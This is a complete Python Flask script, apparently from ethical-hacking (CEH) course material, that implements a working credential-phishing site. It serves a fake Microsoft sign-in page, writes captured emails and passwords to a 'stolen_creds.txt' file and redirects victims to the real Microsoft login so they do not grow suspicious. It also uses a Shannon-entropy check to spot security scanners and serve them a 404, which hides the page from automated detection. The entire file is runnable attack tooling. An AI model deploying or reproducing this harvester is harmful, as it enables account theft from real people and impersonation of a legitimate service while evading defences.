import math
from flask import Flask, request, redirect
import logging

app = Flask(__name__)
# Suppress default Flask output for a cleaner terminal
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)

# =====================================================================
# THE ML/ALGORITHMIC ENGINE: SHANNON ENTROPY
# =====================================================================
def calculate_entropy(password_string):
    """
    Calculates the Shannon Entropy of the input.
    High entropy (> 4.2) usually indicates a machine-generated string.
    Low/Mid entropy (2.5 - 4.0) indicates a human-created password.
    """
    if not password_string:
        return 0
    prob = [float(password_string.count(c)) / len(password_string) for c in dict.fromkeys(list(password_string))]
    entropy = - sum([p * math.log(p) / math.log(2.0) for p in prob])
    return entropy

# =====================================================================
# THE PHISHING SURFACE (CEH Module 9 Vector)
# =====================================================================
@app.route('/')
def login_page():
    # A lightweight, visually convincing fake Microsoft login form
    return '''
    <html style="font-family: 'Segoe UI', Arial, sans-serif; background-color: #f3f2f1; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0;">
        <div style="background-color: white; padding: 40px; box-shadow: 0 2px 6px rgba(0,0,0,0.2); width: 350px;">
            <img src="https://logincdn.msauth.net/shared/1.0/content/images/microsoft_logo_ee5c8d9fb6248c938fd0dc19370e90bd.svg" alt="Microsoft" style="height: 24px; margin-bottom: 20px;">
            <h2 style="margin-top: 0; font-weight: 600; color: #1b1b1b;">Sign in</h2>
            <form action="/auth" method="POST">
                <input type="email" name="email" placeholder="Email, phone, or Skype" required style="width: 100%; padding: 10px; margin-bottom: 15px; border: 1px solid #666; box-sizing: border-box;">
                <input type="password" name="password" placeholder="Password" required style="width: 100%; padding: 10px; margin-bottom: 20px; border: 1px solid #666; box-sizing: border-box;">
                <input type="submit" value="Sign in" style="background-color: #0067b8; color: white; border: none; padding: 10px; width: 100%; cursor: pointer; font-size: 15px;">
            </form>
        </div>
    </html>
    '''

@app.route('/auth', methods=['POST'])
def capture_creds():
    email = request.form.get('email')
    password = request.form.get('password')
    
    # 1. Analyze the input
    entropy_score = calculate_entropy(password)
    
    print(f"\n[*] Target Ping: {request.remote_addr}")
    print(f"[*] Password Entropy Score: {entropy_score:.2f}")
    
    # 2. Execute Defense Evasion Logic
    if entropy_score > 4.2:
        print("[-] ALERT: High Entropy Detected. Likely a security scanner or bot.")
        print("[-] ACTION: Evading detection. Serving 404.")
        return "404 Not Found", 404
        
    # 3. Harvest Payload
    print("[+] HUMAN PATTERN DETECTED. Defenses bypassed.")
    print(f"[!] HARVESTED -> Email: {email} | Password: {password}")
    
    with open("stolen_creds.txt", "a") as f:
        f.write(f"{email}:{password}\n")
        
    # 4. Redirect target to the real site to avoid suspicion
    return redirect("https://login.microsoftonline.com/")

if __name__ == "__main__":
    print("==================================================")
    print("   CEH Mod 9: Evasive Credential Harvester v1.0   ")
    print("==================================================")
    print("[*] Engine: Shannon Entropy Bot Detection Active")
    print("[*] Listening for targets on http://127.0.0.1:5000")
    app.run(port=5000)